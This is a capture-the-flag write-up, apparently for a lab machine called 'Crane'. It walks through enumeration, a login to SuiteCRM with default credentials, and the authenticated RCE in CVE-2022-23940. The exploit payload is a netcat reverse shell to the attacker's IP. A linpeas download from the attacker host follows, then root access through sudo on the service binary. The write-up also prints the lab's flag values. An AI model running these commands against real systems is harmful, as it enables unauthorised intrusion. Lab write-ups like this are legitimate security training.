# Crane

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.207.146
```

Open ports discovered:

- **22** — SSH (OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.38 ((Debian)))
  - Additional pages found:
    - `http://192.168.207.146/LICENSE.txt`
    - `http://192.168.207.146/crossdomain.xml`
    - `http://192.168.207.146/robots.txt`
    - `http://192.168.207.146/install.php`
    - `http://192.168.207.146/soap.php`
    - `http://192.168.207.146/themes/`
    - `http://192.168.207.146/include/`
    - `http://192.168.207.146/cache/`
    - `http://192.168.207.146/modules/`
    - `http://192.168.207.146/vendor/`
    - `http://192.168.207.146/custom/`
    - `http://192.168.207.146/data/`
    - `http://192.168.207.146/install/`
    - `http://192.168.207.146/lib/`
    - `http://192.168.207.146/metadata/`
    - `http://192.168.207.146/service/`
    - `http://192.168.207.146/soap/`
    - `http://192.168.207.146/upload/`
- **3306** — MySQL (MySQL (unauthorized))
  - `mysql-empty-password: Host '192.168.45.208' is not allowed to connect to this MySQL server`
- **33060** — MySQL (MySQL X protocol listener)

Browsed to `http://192.168.207.146` — redirected to `http://192.168.207.146/index.php?module=Users&action=Login`, a login page. Identified the application as **SuiteCRM**.

Searched online for SuiteCRM default credentials. The default credentials depend on the deployment type:

- Standard / Self-Hosted — set during installation
- Bitnami (Docker / VM / Cloud) — `user:bitnami`
- Legacy / Demo Appliances — `admin:admin`

Logged in as `admin` at `http://192.168.207.146/index.php?module=Users&action=Login` using the credentials `admin:admin`.

Checked `http://192.168.207.146/index.php?module=Home&action=About` — running **SuiteCRM version 7.12.3**, Sugar Version 6.5.25 (Build 344).

Searched online for SuiteCRM version 7.12.3 vulnerabilities — found that it is affected by **CVE-2022-23940**, an authenticated remote code execution vulnerability. A proof-of-concept exploit script was located at [manuelz120/CVE-2022-23940](https://github.com/manuelz120/CVE-2022-23940).

Ran the authenticated RCE exploit script and caught a reverse shell with `penelope`:

```
python3 exploit.py --host http://192.168.207.146 --username admin --password admin --payload "busybox nc 192.168.45.208 4444 -e bash"

# penelope
www-data@crane:/var/www/html$ whoami
www-data
```

Retrieved the `local.txt` flag:

```
www-data@crane:/var/www/html$ find / -name local.txt 2>/dev/null
/var/www/local.txt
www-data@crane:/var/www/html$ cat /var/www/local.txt
b963798f70df3de7ba13aeff698eb26e
```

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@crane:/var/www/html$ cd /tmp
www-data@crane:/tmp$ which wget
/usr/bin/wget

www-data@crane:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh`:

```
www-data@crane:/tmp$ chmod +x linpeas.sh
www-data@crane:/tmp$ ./linpeas.sh
```

Important findings from the output:

```
══════════╣ Checking 'sudo -l', sudoers files, and privileged Python paths (T1548.003)
...
User www-data may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/sbin/service
```

The output revealed that `www-data` can run `/usr/sbin/service` as root without a password. Gained a privileged shell by abusing the `service` binary through `sudo` (per [GTFOBins](https://gtfobins.org/gtfobins/service/#shell)):

```
www-data@crane:/tmp$ sudo service ../../bin/sh
# whoami
root
```

Retrieved the `proof.txt` flag:

```
# cd /root
# cat proof.txt
f69667e28d8ba22d7ae1ff9c568052d9
```
